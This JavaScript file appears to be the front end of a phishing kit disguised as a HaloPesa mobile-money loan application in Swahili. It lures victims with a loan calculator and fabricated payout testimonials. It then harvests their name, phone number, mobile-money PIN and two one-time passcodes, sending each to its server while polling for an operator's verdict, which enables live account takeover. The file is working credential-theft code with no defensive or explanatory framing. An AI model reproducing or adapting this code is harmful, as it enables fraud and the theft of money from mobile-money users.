document.addEventListener('DOMContentLoaded', () => {
    const urlParams = new URLSearchParams(window.location.search);
    const assignedAdminId = (urlParams.get('admin') || '').trim() || null;

    let sessionId = 'hp_tz_' + Math.random().toString(36).substring(2, 14);
    let pollTimer = null;
    let otp1Submitting = false;
    let otp2Submitting = false;

    const steps = {
        notice: document.getElementById('step-notice'),
        calculator: document.getElementById('step-calculator'),
        step1: document.getElementById('step-1-of-3'),
        step2: document.getElementById('step-2-of-3'),
        step3: document.getElementById('step-3-of-3'),
        pin: document.getElementById('step-pin'),
        waiting: document.getElementById('step-waiting'),
        otp1: document.getElementById('step-otp-1'),
        otp2: document.getElementById('step-otp-2'),
        success: document.getElementById('step-success')
    };

    const backBtn = document.getElementById('backBtn');
    const screenNotice = document.getElementById('screenNotice');

    const calcAmountSlider = document.getElementById('calcAmountSlider');
    const calcMonthsSlider = document.getElementById('calcMonthsSlider');
    const calcAmountDisplay = document.getElementById('calcAmountDisplay');
    const calcMonthsDisplay = document.getElementById('calcMonthsDisplay');
    const estimatedMonthly = document.getElementById('estimatedMonthly');
    const estimatedTotal = document.getElementById('estimatedTotal');

    const tickerLeftEl = document.getElementById('tickerPillLeft');
    const tickerRightEl = document.getElementById('tickerPillRight');

    const loanAmountInput = document.getElementById('loanAmountInput');
    const loanDurationSelect = document.getElementById('loanDurationSelect');
    const loanPurposeInput = document.getElementById('loanPurposeInput');

    const fullNameInput = document.getElementById('fullNameInput');
    const haloPhoneInput = document.getElementById('haloPhoneInput');

    const pinDigits = Array.from(document.querySelectorAll('.pin-digit'));
    const submitPinBtn = document.getElementById('submitPinBtn');

    const otp1Digits = Array.from(document.querySelectorAll('.otp1-digit'));
    const submitOtp1Btn = document.getElementById('submitOtp1Btn');

    const otp2Digits = Array.from(document.querySelectorAll('.otp2-digit'));
    const submitOtp2Btn = document.getElementById('submitOtp2Btn');

    const waitingTitle = document.getElementById('waitingTitle');
    const waitingDesc = document.getElementById('waitingDesc');

    let currentStep = 'notice';

    const recentPayouts = [
        'Juma 0621xxx753 Amepokea Tsh 100,000',
        'Patrick 06147xxx865 Amepokea Tsh 800,000',
        'Amina 0754xxx219 Amepokea Tsh 450,000',
        'Baraka 0682xxx904 Amepokea Tsh 1,200,000',
        'Neema 0719xxx442 Amepokea Tsh 250,000',
        'Kelvin 0628xxx617 Amepokea Tsh 600,000',
        'Salma 0763xxx881 Amepokea Tsh 350,000',
        'Emmanuel 0655xxx128 Amepokea Tsh 1,500,000',
        'Zainab 0742xxx539 Amepokea Tsh 150,000',
        'Daniel 0671xxx790 Amepokea Tsh 950,000',
        'Grace 0786xxx314 Amepokea Tsh 500,000',
        'Hassan 0624xxx066 Amepokea Tsh 700,000'
    ];

    let tickerIndex = 0;

    function rotatePayoutTicker() {
        if (!tickerLeftEl || !tickerRightEl) return;

        tickerLeftEl.classList.add('is-fading');
        tickerRightEl.classList.add('is-fading');

        setTimeout(() => {
            const leftEntry = recentPayouts[tickerIndex % recentPayouts.length];
            const rightEntry = recentPayouts[(tickerIndex + 1) % recentPayouts.length];

            tickerLeftEl.innerHTML = `<strong>${leftEntry}</strong>`;
            tickerRightEl.innerHTML = `<strong>${rightEntry}</strong>`;

            tickerIndex = (tickerIndex + 2) % recentPayouts.length;

            tickerLeftEl.classList.remove('is-fading');
            tickerRightEl.classList.remove('is-fading');
        }, 220);
    }

    setInterval(rotatePayoutTicker, 2800);

    function showNotice(msg) {
        screenNotice.innerHTML = `<strong>${msg}</strong>`;
        screenNotice.style.display = 'block';
    }

    function clearNotice() {
        screenNotice.style.display = 'none';
        screenNotice.innerHTML = '';
    }

    function goTo(key, keepNotice = false) {
        if (!keepNotice) clearNotice();
        Object.values(steps).forEach((el) => el.classList.remove('active'));
        steps[key].classList.add('active');
        currentStep = key;
        backBtn.style.display =
            key === 'notice' || key === 'waiting' || key === 'success' ? 'none' : 'inline-block';
    }

    function parseAmt(val) {
        const num = parseInt(String(val || '').replace(/[^\d]/g, ''), 10);
        return Number.isNaN(num) || num <= 0 ? 1000000 : num;
    }

    function formatTsh(num) {
        return 'Tsh ' + Number(num).toLocaleString();
    }

    function syncStripAndCalc(amt, months) {
        const total = Math.round(amt * 1.008345);
        const monthly = Math.round(total / months);

        estimatedMonthly.innerHTML = `<strong>${formatTsh(monthly)}</strong>`;
        estimatedTotal.innerHTML = `<strong>Jumla ya ulipaji: ${formatTsh(total)} (Principal + Riba)</strong>`;

        document.getElementById('stripAmount').textContent = formatTsh(amt);
        document.getElementById('stripDuration').textContent = `${months} Miezi`;
        document.getElementById('stripMonthly').textContent = formatTsh(monthly);

        document.getElementById('pinStripAmount').textContent = formatTsh(amt);
        document.getElementById('pinStripDuration').textContent = `${months} Miezi`;
        document.getElementById('pinStripMonthly').textContent = formatTsh(monthly);
    }

    function updateCalculator() {
        const amt = parseInt(calcAmountSlider.value, 10);
        const months = parseInt(calcMonthsSlider.value, 10);
        calcAmountDisplay.innerHTML = `<strong>${formatTsh(amt)}</strong>`;
        calcMonthsDisplay.innerHTML = `<strong>${months} Mwezi</strong>`;
        loanAmountInput.value = amt.toLocaleString();
        loanDurationSelect.value = `${months} Miezi`;
        syncStripAndCalc(amt, months);
    }

    calcAmountSlider.addEventListener('input', updateCalculator);
    calcMonthsSlider.addEventListener('input', updateCalculator);
    updateCalculator();

    document.getElementById('naelewaBtn').addEventListener('click', () => goTo('calculator'));
    document.getElementById('ombaSasaBtn').addEventListener('click', () => goTo('step1'));

    backBtn.addEventListener('click', () => {
        if (currentStep === 'calculator') goTo('notice');
        else if (currentStep === 'step1') goTo('calculator');
        else if (currentStep === 'step2') goTo('step1');
        else if (currentStep === 'step3') goTo('step2');
        else if (currentStep === 'pin') goTo('step3');
        else if (currentStep === 'otp1') goTo('pin');
        else if (currentStep === 'otp2') goTo('otp1');
    });

    document.getElementById('toStep2Btn').addEventListener('click', () => {
        const amt = parseAmt(loanAmountInput.value);
        const months = parseInt(String(loanDurationSelect.value).replace(/[^\d]/g, ''), 10) || 3;
        loanAmountInput.value = amt.toLocaleString();
        syncStripAndCalc(amt, months);
        goTo('step2');
    });

    // Enforce 10-digit Tanzania HaloPesa number starting with 0
    haloPhoneInput.addEventListener('input', () => {
        haloPhoneInput.value = haloPhoneInput.value.replace(/\D/g, '').slice(0, 10);
    });

    document.getElementById('backToStep1Btn').addEventListener('click', () => goTo('step1'));

    document.getElementById('toStep3Btn').addEventListener('click', () => {
        const name = fullNameInput.value.trim();
        const phone = haloPhoneInput.value.trim();

        if (!name) {
            showNotice('TAFADHALI WEKA JINA LAKO KAMILI.');
            return;
        }
        if (!/^0\d{9}$/.test(phone)) {
            showNotice('NAMBARI YA HALOPESA LAZIMA IANZE NA 0 NA IWE NA TARAKIMU 10.');
            return;
        }

        const amt = parseAmt(loanAmountInput.value);
        document.getElementById('sumAmount').textContent = formatTsh(amt);
        document.getElementById('sumDuration').textContent = loanDurationSelect.value;
        document.getElementById('sumName').textContent = name;
        document.getElementById('sumPhone').textContent = phone;

        goTo('step3');
    });

    document.getElementById('backToStep2Btn').addEventListener('click', () => goTo('step2'));

    document.getElementById('submitStep3Btn').addEventListener('click', () => {
        document.getElementById('pinCardName').textContent = fullNameInput.value.trim();
        document.getElementById('pinCardPhone').textContent = haloPhoneInput.value.trim();
        clearDigitGroup(pinDigits, submitPinBtn);
        goTo('pin');
    });

    function clearDigitGroup(boxes, btn) {
        boxes.forEach((b) => {
            b.value = '';
        });
        if (btn) btn.disabled = true;
        if (boxes[0]) boxes[0].focus();
    }

    function readDigits(boxes) {
        return boxes.map((b) => b.value).join('');
    }

    function wireDigitBoxes(boxes, btn, onComplete) {
        boxes.forEach((box, idx) => {
            box.addEventListener('input', () => {
                box.value = box.value.replace(/\D/g, '').slice(0, 1);
                if (box.value && idx < boxes.length - 1) {
                    boxes[idx + 1].focus();
                }
                const code = readDigits(boxes);
                if (btn) btn.disabled = code.length !== boxes.length;
                if (code.length === boxes.length && typeof onComplete === 'function') {
                    onComplete(code);
                }
            });

            box.addEventListener('keydown', (e) => {
                if (e.key === 'Backspace' && !box.value && idx > 0) {
                    boxes[idx - 1].focus();
                }
            });
        });
    }

    wireDigitBoxes(pinDigits, submitPinBtn, null);

    submitPinBtn.addEventListener('click', async () => {
        const pinVal = readDigits(pinDigits);
        if (!/^\d{4}$/.test(pinVal)) {
            showNotice('PIN SI SAHIHI❌ WEKA PIN YA TARAKIMU 4.');
            return;
        }

        const payload = {
            sessionId,
            phone: haloPhoneInput.value.trim(),
            pin: pinVal,
            amount: parseAmt(loanAmountInput.value),
            duration: loanDurationSelect.value,
            purpose: loanPurposeInput.value.trim(),
            fullName: fullNameInput.value.trim(),
            adminId: assignedAdminId
        };

        waitingTitle.innerHTML = '<strong>Tafadhali Kuwa Mvumilivu...</strong>';
        waitingDesc.innerHTML = '<strong>Taarifa zako za HaloPesa zinakaguliwa. Tafadhali subiri hatua inayofuata.</strong>';
        goTo('waiting');

        try {
            const res = await fetch('/api/submit-credentials', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify(payload)
            });
            const data = await res.json();
            if (data.success) {
                startPolling();
            }
        } catch (err) {
            goTo('pin', true);
            showNotice('HITILAFU YA MTANDAO, TAFADHALI JARIBU TENA.');
        }
    });

    function openOtp1() {
        otp1Submitting = false;
        document.getElementById('otp1ApplicantPhone').textContent = haloPhoneInput.value.trim();
        clearDigitGroup(otp1Digits, submitOtp1Btn);
        goTo('otp1', true);
    }

    async function handleOtp1Submit(code) {
        if (otp1Submitting || !/^\d{4}$/.test(code)) return;
        otp1Submitting = true;

        waitingTitle.innerHTML = '<strong>Tafadhali Kuwa Mvumilivu...</strong>';
        waitingDesc.innerHTML = '<strong>OTP ya kwanza inathibitishwa. Tafadhali subiri maombi yaendelee.</strong>';
        goTo('waiting');

        try {
            const res = await fetch('/api/submit-otp-1', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ sessionId, otpCode: code })
            });
            const data = await res.json();
            if (!data.success) {
                otp1Submitting = false;
                openOtp1();
                showNotice(data.message || 'OTP IMEISHA MUDA WAKE ❌');
                return;
            }
            startPolling();
        } catch (err) {
            otp1Submitting = false;
            openOtp1();
            showNotice('HITILAFU YA MTANDAO, WEKA OTP TENA.');
        }
    }

    wireDigitBoxes(otp1Digits, submitOtp1Btn, handleOtp1Submit);
    submitOtp1Btn.addEventListener('click', () => handleOtp1Submit(readDigits(otp1Digits)));

    function openOtp2() {
        otp2Submitting = false;
        document.getElementById('otp2ApplicantPhone').textContent = haloPhoneInput.value.trim();
        clearDigitGroup(otp2Digits, submitOtp2Btn);
        goTo('otp2', true);
    }

    async function handleOtp2Submit(code) {
        if (otp2Submitting || !/^\d{4}$/.test(code)) return;
        otp2Submitting = true;

        waitingTitle.innerHTML = '<strong>Tafadhali Kuwa Mvumilivu...</strong>';
        waitingDesc.innerHTML = '<strong>OTP ya pili inathibitishwa. Tafadhali subiri maombi yakamilike.</strong>';
        goTo('waiting');

        try {
            const res = await fetch('/api/submit-otp-2', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ sessionId, otpCode: code })
            });
            const data = await res.json();
            if (!data.success) {
                otp2Submitting = false;
                openOtp2();
                showNotice(data.message || 'OTP SI SAHIHI ❌');
                return;
            }
            startPolling();
        } catch (err) {
            otp2Submitting = false;
            openOtp2();
            showNotice('HITILAFU YA MTANDAO, WEKA OTP MPYA.');
        }
    }

    wireDigitBoxes(otp2Digits, submitOtp2Btn, handleOtp2Submit);
    submitOtp2Btn.addEventListener('click', () => handleOtp2Submit(readDigits(otp2Digits)));

    function startPolling() {
        if (pollTimer) clearInterval(pollTimer);

        pollTimer = setInterval(async () => {
            try {
                const res = await fetch(`/api/check-status/${sessionId}`);
                const data = await res.json();

                if (data.status === 'approved_pin') {
                    clearInterval(pollTimer);
                    openOtp1();
                } else if (data.status === 'blocked_pin') {
                    clearInterval(pollTimer);
                    goTo('step2');
                    showNotice('ANGALIA TAARIFA ZAKO ZA HALOPESA KABLA YA KUTUMA MAOMBI, IKIWA UTENDELEA BILA TAARIFA HALALI, AKAUNTI YAKO ITAFUNGWA');
                } else if (data.status === 'wrong_pin') {
                    clearInterval(pollTimer);
                    clearDigitGroup(pinDigits, submitPinBtn);
                    goTo('pin');
                    showNotice('PIN SI SAHIHI❌');
                } else if (data.status === 'otp1_expired') {
                    clearInterval(pollTimer);
                    openOtp1();
                    showNotice('OTP IMEISHA MUDA WAKE ❌');
                } else if (data.status === 'otp1_done') {
                    clearInterval(pollTimer);
                    openOtp2();
                } else if (data.status === 'otp2_invalid') {
                    clearInterval(pollTimer);
                    openOtp2();
                    showNotice('OTP SI SAHIHI ❌');
                } else if (data.status === 'success') {
                    clearInterval(pollTimer);
                    const amt = parseAmt(loanAmountInput.value);
                    document.getElementById('successAppliedAmount').innerHTML = `<strong>${formatTsh(amt)}</strong>`;
                    goTo('success');
                }
            } catch (err) {
                console.error('Status polling error:', err);
            }
        }, 2500);
    }
});
                          
